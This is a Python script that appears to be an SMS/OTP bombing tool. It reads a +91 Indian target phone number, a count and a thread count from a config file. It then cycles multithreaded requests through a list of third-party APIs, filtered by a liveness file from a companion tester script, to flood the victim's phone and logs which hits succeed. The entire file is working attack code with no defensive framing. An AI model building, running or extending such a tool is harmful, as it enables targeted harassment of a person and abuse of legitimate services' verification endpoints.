import json, os, sys, time, threading, random, requests
from concurrent.futures import ThreadPoolExecutor
from apis import APIS, _dummy_body, _hdr

# ── load config ───────────────────────────────────────────────
with open("config.json") as f:
    cfg = json.load(f)

TARGET   = cfg["target"]
COUNT    = int(cfg["count"])
INTERVAL = float(cfg["interval"])
THREADS  = int(cfg.get("threads", 8))
TIMEOUT  = int(cfg.get("timeout", 12))

# validate +91
if not TARGET.startswith("+91") or len(TARGET) != 13:
    print(f"ERROR: target must be +91 followed by 10 digits, got {TARGET}")
    sys.exit(1)

# ── filter to live APIs ───────────────────────────────────────
if os.path.exists("live_apis.txt"):
    live = set(x.strip() for x in open("live_apis.txt") if x.strip())
    active = [a for a in APIS if a["name"] in live]
    if not active:
        print("live_apis.txt has no matching APIs — falling back to all")
        active = APIS
    else:
        print(f"Using {len(active)} live APIs from live_apis.txt")
else:
    active = APIS
    print(f"Using all {len(active)} APIs (no live_apis.txt — run tester.py first to filter)")

# ── hit counter ───────────────────────────────────────────────
lock = threading.Lock()
stats = {"ok": 0, "fail": 0, "skip": 0}

def hit(api, idx):
    url, method, kwargs = api["build"](TARGET, _dummy_body())
    if url is None:
        with lock: stats["skip"] += 1
        return

    try:
        if method == "GET":
            r = requests.get(url, timeout=TIMEOUT, **kwargs)
        else:
            r = requests.request(method, url, timeout=TIMEOUT, **kwargs)

        if api["expect"](r):
            with lock: stats["ok"] += 1
            print(f"  [{idx:04d}] {api['name']:12s} OK   http={r.status_code}")
        else:
            with lock: stats["fail"] += 1
            print(f"  [{idx:04d}] {api['name']:12s} MISS http={r.status_code}")
    except Exception as e:
        with lock: stats["fail"] += 1
        print(f"  [{idx:04d}] {api['name']:12s} ERR  {type(e).__name__}")

# ── main loop ─────────────────────────────────────────────────
print(f"\nTarget: {TARGET}")
print(f"Count: {COUNT}  Interval: {INTERVAL}s  Threads: {THREADS}\n")

t0 = time.time()
with ThreadPoolExecutor(max_workers=THREADS) as pool:
    for i in range(1, COUNT + 1):
        api = active[(i - 1) % len(active)]
        pool.submit(hit, api, i)
        time.sleep(INTERVAL)

dt = time.time() - t0
print(f"\n──── done in {dt:.1f}s ────")
print(f"OK: {stats['ok']}   FAIL: {stats['fail']}   SKIP(no key): {stats['skip']}")
